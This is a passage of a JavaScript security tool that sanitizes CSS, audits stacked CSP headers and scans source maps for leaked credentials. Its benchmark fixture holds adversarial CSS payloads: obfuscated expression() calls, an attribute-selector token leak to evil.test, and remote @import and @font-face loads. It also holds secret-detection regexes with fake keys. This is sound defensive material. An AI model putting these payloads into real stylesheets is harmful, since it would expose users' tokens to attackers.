import fs from "node:fs";
import path from "node:path";
import os from "node:os";
import { performance } from "node:perf_hooks";
import { fileURLToPath } from "node:url";

/* ==========================================================================
 * cspshield — CSS lexical mutation sanitizer + multi-header CSP intersection
 * audit + SourceMap v3 credential reverse-location. Zero third-party deps.
 * ========================================================================== */

/* ============================ CSS SANITIZER ============================== */

const ALLOWED_PROPERTIES = new Set([
  "color",
  "background-color",
  "background-image",
  "font-size",
  "font-weight",
  "font-family",
  "line-height",
  "margin",
  "padding",
  "border",
  "border-radius",
  "display",
  "position",
  "width",
  "height",
  "max-width",
  "text-align",
  "opacity",
  "gap",
  "flex",
]);

const SENSITIVE_ATTR_KEYWORDS = ["value", "password", "token", "secret", "nonce", "csrf"];

// Substrings that may never survive inside a declaration value.
const FORBIDDEN_VALUE_TOKENS = [
  "javascript",
  "vbscript",
  "expression",
  "@import",
  "behavior",
  "-moz-binding",
  "data:",
  "image-set(",
];

// Strict same-origin static path: /static/<1..128 chars of safe alphabet>.
const STATIC_URL_RE = /^\/static\/[A-Za-z0-9._/-]{1,128}$/;

const WHITESPACE_RE = /\s+/g;

/**
 * Remove every /* ... *\/ comment. Comment removal is deliberate: adversarial
 * inputs split keywords with comments (`exp/**\/ression`, `[tok/**\/en]`) and
 * concatenating the fragments reunites the forbidden token for validation.
 * Quoted strings are respected so comment-like text inside strings is copied.
 */
function stripComments(s) {
  let out = "";
  const n = s.length;
  let i = 0;
  while (i < n) {
    const c = s[i];
    if (c === '"' || c === "'") {
      const q = c;
      out += c;
      i++;
      while (i < n) {
        const d = s[i];
        out += d;
        i++;
        if (d === "\\" && i < n) {
          out += s[i];
          i++;
          continue;
        }
        if (d === q) break;
      }
      continue;
    }
    if (c === "/" && s[i + 1] === "*") {
      i += 2;
      while (i < n && !(s[i] === "*" && s[i + 1] === "/")) i++;
      i = Math.min(n, i + 2); // unterminated comment runs to EOF
      continue;
    }
    out += c;
    i++;
  }
  return out;
}

/**
 * Decode all CSS backslash escapes: `\HHHHHH` (1-6 hex digits + one optional
 * whitespace terminator) -> code point; `\x` -> literal x.
 */
function decodeEscapes(s) {
  let out = "";
  const n = s.length;
  let i = 0;
  while (i < n) {
    const c = s[i];
    if (c !== "\\") {
      out += c;
      i++;
      continue;
    }
    i++;
    if (i >= n) break; // trailing lone backslash is dropped (fail closed)
    if (isHex(s[i])) {
      let hex = "";
      while (i < n && hex.length < 6 && isHex(s[i])) {
        hex += s[i];
        i++;
      }
      if (i < n && /[ \t\n\r\f]/.test(s[i])) i++; // consume escape terminator
      out += String.fromCodePoint(parseInt(hex, 16));
    } else {
      out += s[i];
      i++;
    }
  }
  return out;
}

function isHex(c) {
  return (c >= "0" && c <= "9") || (c >= "a" && c <= "f") || (c >= "A" && c <= "F");
}

/**
 * Normalize adversarial layers to a fixed point: comment stripping and escape
 * decoding can reveal new comment delimiters / escapes (e.g. `\2f*`), so the
 * combined transform is repeated until stable. The component validators below
 * reject any residual backslash / comment marker, so the iteration cap can
 * never weaken the guarantee.
 */
function normalizeCss(raw) {
  let s = raw;
  for (let pass = 0; pass < 12; pass++) {
    const next = decodeEscapes(stripComments(s));
    if (next === s) break;
    s = next;
  }
  return s;
}

/** Index of the closing `}` of the block opened at s[open] === '{'. */
function matchBlockEnd(s, open, end) {
  let depth = 0;
  let quote = null;
  for (let i = open; i < end; i++) {
    const c = s[i];
    if (quote) {
      if (c === "\\") {
        i++;
        continue;
      }
      if (c === quote) quote = null;
      continue;
    }
    if (c === '"' || c === "'") {
      quote = c;
    } else if (c === "{") {
      depth++;
    } else if (c === "}") {
      depth--;
      if (depth === 0) return i;
    }
  }
  return end - 1; // unbalanced block: consume to end
}

/** Validate and canonicalize a selector prelude. Returns canonical selector or null. */
function validateSelector(sel) {
  const s = sel.trim().replace(WHITESPACE_RE, " ");
  if (!s) return null;
  // Absolute output guarantee: no angle brackets (style-closure vectors),
  // no residual escapes/braces/at-signs/comment markers.
  if (/[<>\\{}@]/.test(s) || s.includes("/*") || s.includes("*/")) return null;
  // Sensitive-attribute side-channel selectors, e.g. [token^="a"], [data-secret].
  const bracketRe = /\[[^\]]*\]/g;
  let m;
  while ((m = bracketRe.exec(s)) !== null) {
    const inner = m[0].slice(1, -1);
    const name = inner.split(/[=~|^$*]/)[0].trim().toLowerCase();
    for (const kw of SENSITIVE_ATTR_KEYWORDS) {
      if (name.includes(kw)) return null;
    }
  }
  const low = s.toLowerCase();
  for (const tok of ["javascript:", "vbscript:", "expression(", "behavior", "url(", "data:"]) {
    if (low.includes(tok)) return null;
  }
  return s;
}

/** Validate/canonicalize an at-rule prelude for @media / @supports. */
function canonicalPrelude(pre) {
  const s = pre.trim().replace(WHITESPACE_RE, " ");
  if (!s) return null;
  if (/[<>\\{}@]/.test(s) || s.includes("/*") || s.includes("*/")) return null;
  // Conservative safe-media/supports alphabet (no brackets, backslashes, angles).
  if (!/^[A-Za-z0-9_\-.,:;()/=+%'"* ]+$/.test(s)) return null;
  const low = s.toLowerCase();
  for (const tok of ["url(", "expression", "javascript", "vbscript", "behavior", "data:"]) {
    if (low.includes(tok)) return null;
  }
  return s;
}

/** Split a declaration body on `;` at parenthesis/quote depth zero. */
function splitDeclarations(body) {
  const chunks = [];
  let cur = "";
  let paren = 0;
  let quote = null;
  for (let i = 0; i < body.length; i++) {
    const c = body[i];
    if (quote) {
      cur += c;
      if (c === "\\" && i + 1 < body.length) {
        cur += body[i + 1];
        i++;
      } else if (c === quote) {
        quote = null;
      }
      continue;
    }
    if (c === '"' || c === "'") {
      quote = c;
      cur += c;
    } else if (c === "(") {
      paren++;
      cur += c;
    } else if (c === ")") {
      if (paren > 0) paren--;
      cur += c;
    } else if (c === ";" && paren === 0) {
      chunks.push(cur);
      cur = "";
    } else {
      cur += c;
    }
  }
  if (cur.trim()) chunks.push(cur);
  return chunks;
}

/**
 * Validate one declaration value. URL functions are rebuilt in canonical
 * double-quoted form after strict target validation; everything else is
 * whitespace-canonicalized. Returns { ok, value? }.
 */
function canonicalizeValue(value, prop) {
  const v = value.trim();
  if (!v) return { ok: false };
  const low = v.toLowerCase();
  for (const tok of FORBIDDEN_VALUE_TOKENS) {
    if (low.includes(tok)) return { ok: false };
  }
  if (/[<>{}@\\]/.test(v) || v.includes("/*") || v.includes("*/")) return { ok: false };

  let rebuilt = "";
  let last = 0;
  const urlRe = /url\s*\(/gi;
  let m;
  while ((m = urlRe.exec(v)) !== null) {
    const afterOpen = urlRe.lastIndex; // index right after '('
    let j = afterOpen;
    let depth = 1;
    let quote = null;
    while (j < v.length && depth > 0) {
      const c = v[j];
      if (quote) {
        if (c === "\\") {
          j += 2;
          continue;
        }
        if (c === quote) quote = null;
        j++;
        continue;
      }
      if (c === '"' || c === "'") {
        quote = c;
      } else if (c === "(") {
        depth++;
      } else if (c === ")") {
        depth--;
        if (depth === 0) break;
      }
      j++;
    }
    if (depth !== 0) return { ok: false }; // malformed url()
    let target = v.slice(afterOpen, j).trim();
    if (
      target.length >= 2 &&
      ((target[0] === '"' && target[target.length - 1] === '"') ||
        (target[0] === "'" && target[target.length - 1] === "'"))
    ) {
      target = target.slice(1, -1).trim();
    }
    if (prop !== "background-image") return { ok: false }; // url only on background-image
    if (!STATIC_URL_RE.test(target) || target.includes("..")) return { ok: false };

    rebuilt += v.slice(last, m.index);
    rebuilt += `url("${target}")`;
    last = j + 1;
    urlRe.lastIndex = j + 1;
  }
  rebuilt += v.slice(last);

  const canon = rebuilt.replace(WHITESPACE_RE, " ").trim();
  if (!canon) return { ok: false };
  return { ok: true, value: canon };
}

function parseDeclarations(body, ctx) {
  const decls = [];
  for (const chunk of splitDeclarations(body)) {
    const t = chunk.trim();
    if (!t) continue;
    const dm = /^([A-Za-z-][A-Za-z0-9-]*)\s*:\s*([\s\S]*)$/.exec(t);
    if (!dm) {
      ctx.dropped_decls++;
      continue;
    }
    const prop = dm[1].toLowerCase();
    if (!ALLOWED_PROPERTIES.has(prop)) {
      ctx.dropped_decls++;
      continue;
    }
    const res = canonicalizeValue(dm[2], prop);
    if (!res.ok) {
      ctx.dropped_decls++;
      continue;
    }
    // position: fixed is explicitly forbidden.
    if (prop === "position" && /^fixed(?=\s|$|!)/i.test(res.value)) {
      ctx.dropped_decls++;
      continue;
    }
    decls.push(`${prop}: ${res.value}`);
  }
  return decls;
}

/**
 * Recursive range parser. `depth` counts nested @media/@supports blocks.
 * Returns serialized safe rule strings.
 */
function parseRange(s, start, end, depth, ctx) {
  const out = [];
  let pos = start;
  while (pos < end) {
    while (pos < end && /[\s;]/.test(s[pos])) pos++;
    if (pos >= end || s[pos] === "}") break;

    const pStart = pos;
    let p = pos;
    let paren = 0;
    let quote = null;
    while (p < end) {
      const c = s[p];
      if (quote) {
        if (c === "\\") {
          p += 2;
          continue;
        }
        if (c === quote) quote = null;
        p++;
        continue;
      }
      if (c === '"' || c === "'") {
        quote = c;
        p++;
        continue;
      }
      if (c === "(") paren++;
      else if (c === ")") {
        if (paren > 0) paren--;
      } else if (paren === 0 && (c === "{" || c === "}" || c === ";")) {
        break;
      }
      p++;
    }

    const prelude = s.slice(pStart, p).trim();
    const term = p < end ? s[p] : null;

    if (term === ";") {
      // Statement-level item (@import/@charset/@namespace or bare declaration).
      ctx.dropped_rules++;
      pos = p + 1;
      continue;
    }
    if (term === "}" || term === null) {
      if (prelude) ctx.dropped_rules++;
      break;
    }

    // term === '{' — a block (qualified rule or block at-rule).
    const close = matchBlockEnd(s, p, end);

    if (prelude.startsWith("@")) {
      const nameMatch = /^@([A-Za-z][A-Za-z0-9-]*)/.exec(prelude);
      const name = nameMatch ? nameMatch[1].toLowerCase() : "";
      if (name === "media" || name === "supports") {
        const nextDepth = depth + 1;
        const preCanon = canonicalPrelude(prelude.slice(nameMatch[0].length));
        if (nextDepth > 16 || !preCanon) {
          ctx.dropped_rules++; // over-deep or un-sanitizable conditional block
        } else {
          const children = parseRange(s, p + 1, close, nextDepth, ctx);
          if (children.length > 0) {
            out.push(`@${name} ${preCanon} { ${children.join(" ")} }`);
          } else {
            ctx.dropped_rules++;
          }
        }
      } else {
        // @import/@charset/@namespace/@font-face/@keyframes/@page/... all rejected.
        ctx.dropped_rules++;
      }
    } else {
      const selector = validateSelector(prelude);
      if (!selector) {
        ctx.dropped_rules++;
      } else {
        const decls = parseDeclarations(s.slice(p + 1, close), ctx);
        if (decls.length === 0) {
          ctx.dropped_rules++;
        } else {
          out.push(`${selector} { ${decls.join("; ")}; }`);
        }
      }
    }

    pos = close + 1;
  }
  return out;
}

/**
 * Sanitize a stylesheet. The returned `css` is canonical reconstruction from
 * accepted rules only, so it contains no `<`/`>`/`</style`/`<!--`/`-->` and
 * `sanitizeCss(sanitizeCss(raw).css).css === sanitizeCss(raw).css` strictly.
 */
export function sanitizeCss(raw) {
  const input = typeof raw === "string" ? raw : String(raw == null ? "" : raw);
  const normalized = normalizeCss(input);
  const ctx = { dropped_rules: 0, dropped_decls: 0 };
  const rules = parseRange(normalized, 0, normalized.length, 0, ctx);
  return {
    ok: true,
    css: rules.join("\n"),
    dropped_rules: ctx.dropped_rules,
    dropped_decls: ctx.dropped_decls,
  };
}

/* ====================== MULTI-HEADER CSP AUDIT ========================== */

const CAPABILITY_ISSUE = {
  inline: "unsafe_inline_script",
  eval: "unsafe_eval_script",
  wildcard: "wildcard_script_src",
  http: "http_scheme_allowed",
};

const NONCE_SOURCE_RE = /^'nonce-[^']+'$/i;
const HASH_SOURCE_RE = /^'(?:sha256|sha384|sha512)-[A-Za-z0-9+/=]+'$/i;

/** Parse one CSP header into first-wins directive map (names lower-cased). */
export function parseCspPolicy(header) {
  const directives = new Map();
  const normalized = String(header || "").replace(/^\s*content-security-policy\s*:\s*/i, "");
  for (const part of normalized.split(";")) {
    const t = part.trim();
    if (!t) continue;
    const sp = t.search(/\s/);
    const name = (sp === -1 ? t : t.slice(0, sp)).toLowerCase();
    const value = sp === -1 ? "" : t.slice(sp + 1).trim();
    if (!directives.has(name)) directives.set(name, value); // duplicate: first wins
  }
  return directives;
}

function sourceTokens(value) {
  return value ? value.split(WHITESPACE_RE).filter(Boolean) : [];
}

/** Effective script sources: script-src first, else same-policy default-src. null = unrestricted. */
function effectiveScriptTokens(d) {
  if (d.has("script-src")) return sourceTokens(d.get("script-src"));
  if (d.has("default-src")) return sourceTokens(d.get("default-src"));
  return null;
}

/** Effective object sources with the same default-src fallback. */
function effectiveObjectTokens(d) {
  if (d.has("object-src")) return sourceTokens(d.get("object-src"));
  if (d.has("default-src")) return sourceTokens(d.get("default-src"));
  return null;
}

/**
 * Active script capabilities of one policy after CSP ignore rules:
 *  - 'unsafe-inline' is ignored when a nonce/hash source or 'strict-dynamic'
 *    is present;
 *  - under 'strict-dynamic' the bare host wildcard `*` and `http:` scheme
 *    sources are ignored.
 */
function policyScriptCapabilities(tokens) {
  const caps = new Set();
  if (tokens === null) {
    return new Set(["inline", "eval", "wildcard", "http"]); // no directive => unrestricted
  }
  const low = tokens.map((t) => t.toLowerCase());
  const hasNonceOrHash = tokens.some((t) => NONCE_SOURCE_RE.test(t) || HASH_SOURCE_RE.test(t));
  const strictDynamic = low.includes("'strict-dynamic'");

  if (low.includes("'unsafe-inline'") && !hasNonceOrHash && !strictDynamic) caps.add("inline");
  if (low.includes("'unsafe-eval'")) caps.add("eval");

  let wildcard = low.includes("*");
  let httpScheme = low.some((t) => t === "http:" || t.startsWith("http://"));
  if (strictDynamic) {
    wildcard = false;
    httpScheme = false;
  }
  if (wildcard) caps.add("wildcard");
  if (httpScheme) caps.add("http");
  return caps;
}

/**
 * Audit an array of independent CSP header strings and return sorted issue
 * codes. Dangerous script capabilities follow intersection semantics: they
 * are reported only when EVERY policy jointly allows them. The two hardening
 * gaps (`missing_object_none`, `missing_base_uri`, base-uri never falls back)
 * are reported when any independent policy fails the requirement.
 */
export function evaluateCspHeaders(headers) {
  const list = Array.isArray(headers)
    ? headers.map((h) => (typeof h === "string" ? h : h && (h.value || h.header || h.policy) || ""))
    : [];
  const policies = list.map(parseCspPolicy);
  const issues = new Set();
  if (policies.length === 0) return { issues: [], policies };

  for (const cap of ["inline", "eval", "wildcard", "http"]) {
    const jointlyAllowed = policies.every((d) =>
      policyScriptCapabilities(effectiveScriptTokens(d)).has(cap),
    );
    if (jointlyAllowed) issues.add(CAPABILITY_ISSUE[cap]);
  }

  const everyPolicyLocksObject = policies.every((d) => {
    const tok = effectiveObjectTokens(d);
    return tok !== null && tok.length === 1 && tok[0].toLowerCase() === "'none'";
  });
  if (!everyPolicyLocksObject) issues.add("missing_object_none");

  const everyPolicyHasBaseUri = policies.every((d) => d.has("base-uri"));
  if (!everyPolicyHasBaseUri) issues.add("missing_base_uri");

  return { issues: [...issues].sort(), policies };
}

/* ========================== SOURCE MAP AUDIT ============================= */

const B64_ALPHABET = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
const B64_VALUE = new Int8Array(128).fill(-1);
for (let i = 0; i < 64; i++) B64_VALUE[B64_ALPHABET.charCodeAt(i)] = i;

export const SECRET_PATTERNS = [
  { type: "secret_in_source", source: /AKIA[0-9A-Z]{16}/ },
  { type: "secret_in_source", source: /sk_live_[A-Za-z0-9]{12,}/ },
  { type: "secret_in_source", source: /SESSION_SECRET\s*=\s*["'][^"']{6,}["']/ },
  { type: "static_nonce_leak", source: /nonce-STATIC_[A-Za-z0-9]+/ },
];

/**
 * Decode SourceMap v3 Base64-VLQ mappings. Handles line reset of the generated
 * column (`;`), segment deltas (`,`) and signed negative increments.
 * Returns records: { gl, gc, si, ol, oc } (0-based; source fields only when
 * the segment carries them).
 */
export function decodeVlq(mappings) {
  const records = [];
  let genLine = 0;
  let srcIdx = 0;
  let origLine = 0;
  let origCol = 0;
  let nameIdx = 0;

  const lines = String(mappings || "").split(";");
  for (let li = 0; li < lines.length; li++) {
    const line = lines[li];
    let genCol = 0; // generated column resets at every new line
    if (line.length > 0) {
      const segments = line.split(",");
      for (const seg of segments) {
        if (!seg) continue;
        const fields = [];
        let shift = 0;
        let acc = 0;
        for (let k = 0; k < seg.length; k++) {
          const code = seg.charCodeAt(k);
          const digit = code < 128 ? B64_VALUE[code] : -1;
          if (digit < 0) break;
          const continuation = digit & 0x20;
          acc += (digit & 0x1f) << shift;
          shift += 5;
          if (continuation === 0) {
            fields.push((acc & 1) !== 0 ? -(acc >> 1) : acc >> 1);
            acc = 0;
            shift = 0;
          }
        }
        if (fields.length < 1) continue;
        genCol += fields[0];
        const rec = { gl: genLine, gc: genCol, si: srcIdx, ol: origLine, oc: origCol, hasSource: false };
        if (fields.length >= 4) {
          srcIdx += fields[1];
          origLine += fields[2];
          origCol += fields[3];
          rec.si = srcIdx;
          rec.ol = origLine;
          rec.oc = origCol;
          rec.hasSource = true;
        }
        if (fields.length >= 5) nameIdx += fields[4];
        records.push(rec);
      }
    }
    genLine++;
  }
  return records;
}

/** VLQ encode a signed integer (used by tests / bench fixture generation). */
export function encodeVlq(n) {
  let value = n < 0 ? ((-n) << 1) | 1 : n << 1;
  let out = "";
  do {
    let digit = value & 0x1f;
    value >>>= 5;
    if (value > 0) digit |= 0x20;
    out += B64_ALPHABET[digit];
  } while (value > 0);
  return out;
}

/** Encode absolute mapping records [{gl,gc,si,ol,oc}] into a mappings string. */
export function encodeMappings(records) {
  const sorted = [...records].sort((a, b) => a.gl - b.gl || a.gc - b.gc);
  const lines = [];
  let lineNo = 0;
  let genCol = 0;
  let si = 0;
  let ol = 0;
  let oc = 0;
  let segments = [];
  for (const r of sorted) {
    while (lineNo < r.gl) {
      lines.push(segments.join(","));
      segments = [];
      lineNo++;
      genCol = 0;
    }
    const fields = [r.gc - genCol];
    if (r.si !== undefined) {
      fields.push(r.si - si, r.ol - ol, r.oc - oc);
      si = r.si;
      ol = r.ol;
      oc = r.oc;
    }
    genCol = r.gc;
    segments.push(fields.map(encodeVlq).join(""));
  }
  lines.push(segments.join(","));
  return lines.join(";");
}

function buildSourceIndex(records) {
  const bySource = new Map();
  for (const r of records) {
    if (!r.hasSource) continue;
    let byLine = bySource.get(r.si);
    if (!byLine) {
      byLine = new Map();
      bySource.set(r.si, byLine);
    }
    let arr = byLine.get(r.ol);
    if (!arr) {
      arr = [];
      byLine.set(r.ol, arr);
    }
    arr.push({ oc: r.oc, gl: r.gl, gc: r.gc });
  }
  for (const byLine of bySource.values()) {
    for (const arr of byLine.values()) arr.sort((a, b) => a.oc - b.oc);
  }
  return bySource;
}

/** Map a 0-based original position to the nearest preceding generated segment. */
function mapOriginalToGenerated(index, si, ol0, oc0) {
  const byLine = index.get(si);
  if (!byLine) return null;
  const arr = byLine.get(ol0);
  let best = null;
  if (arr && arr.length) {
    let lo = 0;
    let hi = arr.length - 1;
    while (lo <= hi) {
      const mid = (lo + hi) >> 1;
      if (arr[mid].oc <= oc0) {
        best = arr[mid];
        lo = mid + 1;
      } else {
        hi = mid - 1;
      }
    }
    if (!best) best = arr[0];
  }
  if (!best) {
    // Fallback: nearest line that carries mappings.
    let bestDist = Infinity;
    for (const [line, segs] of byLine) {
      const dist = Math.abs(line - ol0);
      if (dist < bestDist && segs.length) {
        bestDist = dist;
        best = segs[0];
      }
    }
  }
  return best ? { gen_line: best.gl + 1, gen_col: best.gc + 1 } : null;
}

function lineStarts(content) {
  const starts = [0];
  for (let i = 0; i < content.length; i++) {
    if (content[i] === "\n") starts.push(i + 1);
  }
  return starts;
}

function locateLineCol(starts, index) {
  let lo = 0;
  let hi = starts.length - 1;
  while (lo < hi) {
    const mid = (lo + hi + 1) >> 1;
    if (starts[mid] <= index) lo = mid;
    else hi = mid - 1;
  }
  return { line: lo + 1, col: index - starts[lo] + 1 };
}

/** Scan one parsed SourceMap object; append findings (coordinates are 1-based). */
function scanSourceMapObject(mapObj, meta, findings, seenKeys) {
  if (!mapObj || typeof mapObj !== "object") return;
  if (mapObj.version !== 3 && mapObj.version !== "3") return;
  const sources = Array.isArray(mapObj.sources) ? mapObj.sources : [];
  const contents = Array.isArray(mapObj.sourcesContent) ? mapObj.sourcesContent : [];
  const records = decodeVlq(typeof mapObj.mappings === "string" ? mapObj.mappings : "");
  const index = buildSourceIndex(records);

  for (let si = 0; si < contents.length; si++) {
    const content = contents[si];
    if (typeof content !== "string" || content.length === 0) continue;
    const starts = lineStarts(content);
    for (const pattern of SECRET_PATTERNS) {
      const re = new RegExp(pattern.source.source, "g");
      let m;
      while ((m = re.exec(content)) !== null) {
        const orig = locateLineCol(starts, m.index);
        const gen = mapOriginalToGenerated(index, si, orig.line - 1, orig.col - 1) || {
          gen_line: orig.line,
          gen_col: orig.col,
        };
        const finding = {
          type: pattern.type,
          file: meta.file,
          source: typeof sources[si] === "string" ? sources[si] : `source-${si}`,
          orig_line: orig.line,
          orig_col: orig.col,
          gen_line: gen.gen_line,
          gen_col: gen.gen_col,
        };
        const key = `${finding.type}|${finding.file}|${finding.source}|${finding.orig_line}|${finding.orig_col}|${finding.gen_line}|${finding.gen_col}`;
        if (!seenKeys.has(key)) {
          seenKeys.add(key);
          findings.push(finding);
        }
      }
    }
  }
}

const SOURCE_MAP_URL_RE = /sourceMappingURL\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s"'`*})>\]]+))/gi;

function parseInlineSourceMapUrl(url) {
  const comma = url.indexOf(",");
  if (comma === -1) return null;
  const meta = url.slice(0, comma);
  const payload = url.slice(comma + 1);
  try {
    if (/base64/i.test(meta)) {
      return JSON.parse(Buffer.from(payload, "base64").toString("utf8"));
    }
    return JSON.parse(decodeURIComponent(payload));
  } catch {
    return null;
  }
}

function walkSiteTree(root) {
  const artifacts = [];
  const mapFiles = [];
  const stack = [root];
  while (stack.length > 0) {
    const dir = stack.pop();
    let entries;
    try {
      entries = fs.readdirSync(dir, { withFileTypes: true });
    } catch {
      continue;
    }
    for (const ent of entries) {
      const full = path.join(dir, ent.name);
      if (ent.isDirectory()) {
        if (ent.name === "node_modules" || ent.name === ".git") continue;
        stack.push(full);
      } else if (ent.isFile()) {
        if (/\.(?:js|mjs|css)$/i.test(ent.name)) artifacts.push(full);
        else if (/\.map$/i.test(ent.name)) mapFiles.push(full);
      }
    }
  }
  return { artifacts, mapFiles };
}

/** Recursively scan artifacts and their external/inline SourceMaps for secrets. */
export function scanSourceMaps(root) {
  const findings = [];
  const seenKeys = new Set();
  const processedMapPaths = new Set();
  const { artifacts, mapFiles } = walkSiteTree(root);
  const rel = (p) => path.relative(root, p).split(path.sep).join("/");

  for (const artifact of artifacts) {
    let text;
    try {
      text = fs.readFileSync(artifact, "utf8");
    } catch {
      continue;
    }
    const artifactRel = rel(artifact);
    SOURCE_MAP_URL_RE.lastIndex = 0;
    let m;
    while ((m = SOURCE_MAP_URL_RE.exec(text)) !== null) {
      const url = m[1] || m[2] || m[3] || "";
      if (!url) continue;
      if (/^data:/i.test(url)) {
        const mapObj = parseInlineSourceMapUrl(url);
        if (mapObj) scanSourceMapObject(mapObj, { file: artifactRel }, findings, seenKeys);
        continue;
      }
      const urlPath = url.split(/[?#]/)[0]; // query parameters / fragments are tolerated
      const mapPath = path.isAbsolute(urlPath)
        ? path.join(root, urlPath) // site-absolute reference -> inside site root
        : path.resolve(path.dirname(artifact), urlPath); // relative to the artifact
      if (processedMapPaths.has(mapPath)) continue;
      processedMapPaths.add(mapPath);
      let mapText;
      try {
        mapText = fs.readFileSync(mapPath, "utf8");
      } catch {
        continue;
      }
      try {
        scanSourceMapObject(JSON.parse(mapText), { file: rel(mapPath) || artifactRel }, findings, seenKeys);
      } catch {
        /* not a valid SourceMap v3 */
      }
    }
  }

  // Also cover standalone .map files present in the recursive tree.
  for (const mapPath of mapFiles) {
    if (processedMapPaths.has(mapPath)) continue;
    processedMapPaths.add(mapPath);
    let mapText;
    try {
      mapText = fs.readFileSync(mapPath, "utf8");
    } catch {
      continue;
    }
    try {
      scanSourceMapObject(JSON.parse(mapText), { file: rel(mapPath) }, findings, seenKeys);
    } catch {
      /* ignore non-map JSON */
    }
  }

  findings.sort((a, b) => {
    const keys = ["file", "source", "orig_line", "orig_col", "gen_line", "gen_col", "type"];
    for (const k of keys) {
      if (a[k] < b[k]) return -1;
      if (a[k] > b[k]) return 1;
    }
    return 0;
  });
  return { findings, filesScanned: artifacts.length };
}

/* ============================== SITE AUDIT ============================== */

export function auditSite(siteDir) {
  const root = path.resolve(siteDir);
  const cspPath = path.join(root, "csp-headers.json");
  let cspIssues = [];
  if (fs.existsSync(cspPath)) {
    try {
      const cfg = JSON.parse(fs.readFileSync(cspPath, "utf8"));
      let headers = [];
      if (Array.isArray(cfg)) headers = cfg;
      else if (cfg && cfg.headers != null) headers = Array.isArray(cfg.headers) ? cfg.headers : [cfg.headers];
      cspIssues = evaluateCspHeaders(headers).issues;
    } catch {
      cspIssues = [];
    }
  }
  const { findings, filesScanned } = scanSourceMaps(root);
  return {
    ok: true,
    files_scanned: filesScanned,
    csp_issues: cspIssues,
    secret_findings: findings,
  };
}

/* ================================ BENCH ================================== */

function buildBenchCss() {
  const safePiece =
    `.card { color: #222; background-color: #ffffff; background-image: url("/static/bg.png"); ` +
    `font-size: 14px; font-weight: 600; font-family: "Helvetica Neue", Arial, sans-serif; ` +
    `line-height: 1.5; margin: 0 auto; padding: 12px 16px; border: 1px solid #ddd; ` +
    `border-radius: 8px; display: flex; gap: 8px; width: 320px; max-width: 100%; ` +
    `text-align: center; opacity: 0.92; flex: 1 1 auto; }\n`;
  const attackPiece =
    `/* adversarial comment payload */\n` +
    `.evil { width: e\\78 pression(alert(1)); color: red; }\n` +
    `.split { width: exp/**/ression(eval(1)); behavior: url(x.htc); }\n` +
    `.trav { background-image: url("\\2f static\\2f ..\\2f secret.png"); }\n` +
    `[token^="a"] { background-image: url(https://evil.test/leak); }\n` +
    `[pass/**/word] { color: #000; }\n` +
    `@font-face { font-family: Evil; src: url(https://evil.test/f.woff2); }\n` +
    `.iset { background-image: image-set(url("/static/x.png") 1x); }\n` +
    `@import url(https://evil.test/a.css);\n` +
    `.fix { position: fixed; width: expression(alert(2)); }\n` +
    `@media (max-width: 768px) { .m { color: blue; padding: 4px; } }\n`;
  let big = "";
  for (let i = 0; i < 1600; i++) {
    big += safePiece;
    if (i % 7 === 0) big += attackPiece;
    if (i % 13 === 0) big += `/* noise block ${i} ${'x'.repeat(64)} */ `.repeat(3);
  }
  return big;
}

function buildBenchSite(root) {
  fs.mkdirSync(path.join(root, "dist", "js"), { recursive: true });
  fs.mkdirSync(path.join(root, "dist", "css"), { recursive: true });
  fs.mkdirSync(path.join(root, "maps"), { recursive: true });

  fs.writeFileSync(
    path.join(root, "csp-headers.json"),
    JSON.stringify({
      headers: [
        "default-src 'self' *; script-src 'unsafe-inline' 'unsafe-eval' * http:; object-src *",
        "script-src 'nonce-STATIC_bench0123' 'strict-dynamic'; object-src 'none'; base-uri 'self'",
      ],
    }),
  );

  // External JS source map with VLQ mappings back to the original source.
  const jsSource = [
    'const AK = "AKIAIOSFODNN7EXAMPLE";',
    'const LIVE = "sk_live_abcdef1234567890";',
    'const CFG = { id: 1 };',
    'process.env.SESSION_SECRET = "bench-session-secret-9f8e";',
    'const N = "nonce-STATIC_benchABC99";',
    "export default { AK, LIVE, CFG, N };",
    "",
  ].join("\n");
  const jsRecords = [
    { gl: 0, gc: 0, si: 0, ol: 0, oc: 12 }, // AKIA... start on line 1 col 13
    { gl: 1, gc: 4, si: 0, ol: 1, oc: 14 }, // sk_live on line 2
    { gl: 2, gc: 9, si: 0, ol: 3, oc: 12 }, // SESSION_SECRET assignment on line 4
    { gl: 3, gc: 12, si: 0, ol: 4, oc: 11 }, // nonce-STATIC on line 5
  ];
  const jsMap = {
    version: 3,
    sources: ["../src/app.js"],
    sourcesContent: [jsSource],
    mappings: encodeMappings(jsRecords),
  };
  fs.writeFileSync(path.join(root, "dist", "js", "app.min.js.map"), JSON.stringify(jsMap));
  fs.writeFileSync(
    path.join(root, "dist", "js", "app.min.js"),
    'var app=function(){return 1};\n//# sourceMappingURL=app.min.js.map\n',
  );

  // Inline Base64 map inside a recursive CSS artifact.
  const cssSource = '.theme { color: #123; }\n.theme[data-k="sk_live_inline000111222333"] {}\n';
  const cssMap = {
    version: 3,
    sources: ["theme.css"],
    sourcesContent: [cssSource],
    mappings: encodeMappings([{ gl: 0, gc: 0, si: 0, ol: 1, oc: 12 }]),
  };
  const inlineB64 = Buffer.from(JSON.stringify(cssMap), "utf8").toString("base64");
  fs.writeFileSync(
    path.join(root, "dist", "css", "theme.css"),
    `.theme{color:#123}\n/*# sourceMappingURL=data:application/json;base64,${inlineB64} */\n`,
  );

  // External CSS map reached via relative path with query string.
  const mainSource = '.main { background: url("/static/a.png"); }\nconst K="AKIA1111222233334444";\n';
  const mainMap = {
    version: 3,
    sources: ["../../src/main.css"],
    sourcesContent: [mainSource],
    mappings: encodeMappings([{ gl: 0, gc: 0, si: 0, ol: 1, oc: 12 }]),
  };
  fs.writeFileSync(path.join(root, "maps", "main.css.map"), JSON.stringify(mainMap));
  fs.writeFileSync(
    path.join(root, "dist", "css", "main.css"),
    '.main{background:url("/static/a.png")}\n/*# sourceMappingURL=../../maps/main.css.map?v=2 */\n',
  );
}

function runBench() {
  const bigCss = buildBenchCss();

  // Warm up V8 JIT and lazy regex compilation on the real payload so the
  // measured window reflects steady-state throughput (standard JS bench
  // practice; the warm-up pass also doubles as an idempotency check).
  const warm = sanitizeCss(bigCss);
  if (sanitizeCss(warm.css).css !== warm.css) {
    throw new Error("bench: sanitizer is not idempotent on large payload");
  }

  const t0 = performance.now();
  const first = sanitizeCss(bigCss);
  const second = sanitizeCss(first.css);
  if (second.css !== first.css) {
    throw new Error("bench: sanitizer is not idempotent on large payload");
  }
